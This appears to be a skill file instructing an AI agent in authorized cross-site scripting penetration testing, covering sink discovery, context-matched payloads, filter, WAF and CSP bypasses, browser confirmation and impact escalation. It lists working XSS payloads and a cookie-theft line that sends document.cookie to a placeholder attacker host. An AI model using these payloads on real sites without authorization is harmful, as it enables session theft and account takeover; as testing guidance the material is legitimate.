---
name: xss
description: "Invoke skill when the engagement authorizes cross-site scripting testing: reflection and DOM sink discovery, context analysis, encoding and CSP bypass, stored and blind XSS, DOM clobbering, and impact escalation to session theft or account takeover."
---

# Cross-Site Scripting

Companion to `api-security`. Standing finding quality gates apply — an alert box is not a finding; a payload that survives the app's own encoding and executes in a real browser context is.

## Boundaries

- Prove execution in a browser, not by grepping the response for your payload. A reflected string that never parses as markup is not XSS.
- Stored XSS: write once, read once, then clean up if the app has no delete.
- Blind XSS needs a listener you control; record the exact callback URL and the request that fired it.
- Do not fire a payload that mutates state (`fetch` to a delete endpoint) unless the finding needs it.

## Phase 1: find the sink

Reflection points, in order of yield:

- Search, error, and echo parameters: `q=`, `s=`, `msg=`, `error=`, `name=`, `redirect=`
- Path segments and 404 pages that echo the path
- Headers echoed into the page: `Referer`, `User-Agent`, `X-Forwarded-Host`
- Stored fields: profile name/bio, comments, filenames, ticket subjects, support messages
- DOM sinks in JS: `innerHTML`, `outerHTML`, `document.write`, `insertAdjacentHTML`, `eval`, `setTimeout(string)`, `location`, `jQuery.html()`, `$()` with a hash
- PostMessage handlers without an `origin` check
- JSONP callbacks, `callback=` parameters

## Phase 2: determine the context

The context decides the payload. Read the surrounding bytes, do not guess:

| Context | Break out with |
|---|---|
| `<div>HERE</div>` | `<img src=x onerror=alert(1)>` |
| `<input value="HERE">` | `"><img src=x onerror=alert(1)>` |
| `<script>var a='HERE'</script>` | `';alert(1)//` |
| `<script>var a=HERE</script>` | `alert(1)` |
| `<a href="HERE">` | `javascript:alert(1)` |
| HTML comment `<!--HERE-->` | `--><img src=x onerror=alert(1)>` |
| `<textarea>HERE</textarea>` | `</textarea><img src=x onerror=alert(1)>` |
| Attribute without quotes `x=HERE` | `onmouseover=alert(1) autofocus` |

## Phase 3: get past the filter

- Tag/attribute case: `<ImG sRc=x OnErRoR=alert(1)>`
- Alternative handlers: `onerror`, `onload`, `onfocus` + `autofocus`, `onanimationstart`, `ontoggle` + `open`
- No-parenthesis: `alert\`1\``, `onerror=alert;throw 1`
- Encoding: HTML entities `&#x61;`, `&#97;`, URL, double-URL, unicode escapes in JS context
- Tag alternatives when `<script>` and `<img>` are stripped: `<svg onload=>`, `<details open ontoggle=>`, `<video><source onerror=>`, `<body onpageshow=>`
- WAF-specific: `<svg/onload=alert(1)>`, `<img src=x onerror="alert(1)">` with mixed quoting
- CSP present: check `script-src` for `unsafe-inline`, a JSONP host, or an allowlisted CDN with a known gadget. `base-uri` missing → base tag injection.

## Phase 4: confirm execution

```bash
# quick reflection check first
curl -s "https://host/search?q=abc123" | grep -o '.\{40\}abc123.\{40\}'

# then a real browser, which is the only proof
playwright-cli open "https://host/search?q=<img src=x onerror=document.title='XSS'>"
playwright-cli eval "document.title"
```

For blind XSS, use an interactsh or webhook URL as the payload body and watch for the callback with the victim's UA and referer.

## Phase 5: escalate the impact

- Session theft: `fetch('https://attacker/?c='+document.cookie)` — note `HttpOnly` blocks it, then pivot to a token in `localStorage` or a same-origin API call
- Account takeover without cookies: read a CSRF token from the DOM and POST a password change
- Keylogging on a login page (stored XSS in a shared header)
- BeEF-style hooking only when the engagement wants a persistent console; otherwise a `fetch` beacon is enough
- DOM XSS: prove the source→sink path in the JS, then the payload that reaches it

## Tools

`dalfox` is the automated pass; it is a **tool, not a skill** — run it through Bash. v3 takes the target positionally and has no `-u`/`--url`/`--target`:

```bash
dalfox scan "https://host/search?q=1" -o dalfox.txt --silence
dalfox scan "https://host/search?q=1" --waf-bypass --deep-domxss
```

Output is `-o FILE`, quiet is `--silence` (not `--silent`), the WAF flag is `--waf-bypass` (there is no `--cloudflare-bypass`). `playwright-cli` is the proof step, `curl` only the reflection check.

## Completion self-check

- [ ] The context is named and the payload matches it
- [ ] Execution proven in a browser (title change, callback, or console output), not by string match
- [ ] The filter that was bypassed is named, with the payload that bypassed it
- [ ] Impact stated: what the attacker gets (cookie, token, action) and what blocks it (HttpOnly, CSP, SameSite)
- [ ] Stored XSS names the write endpoint and the read endpoint separately

## Worker checklist

- [ ] Baseline response saved; reflection confirmed before any payload work
- [ ] `playwright-cli` used for proof — a curl grep alone is not execution
- [ ] One payload per context, not a shotgun of twenty
- [ ] Blind XSS listener URL recorded in the evidence
- [ ] Stored payload cleaned up or its ID recorded
- [ ] `report_finding` only after execution; a reflected-but-encoded string is an inferred fact

## Penetration testing checklist

- [ ] Every reflection point enumerated: query, path, header, stored field, DOM sink
- [ ] Context determined for each before payload selection
- [ ] Filter/WAF bypass attempted with at least three distinct techniques
- [ ] CSP read and, if present, bypass path identified or the block recorded
- [ ] Execution proven in a browser with a visible effect
- [ ] Impact escalated to session/token/action where possible
- [ ] DOM sources traced to sinks in the JS bundle
- [ ] Evidence carries the payload, the browser proof, and the blocked defenses
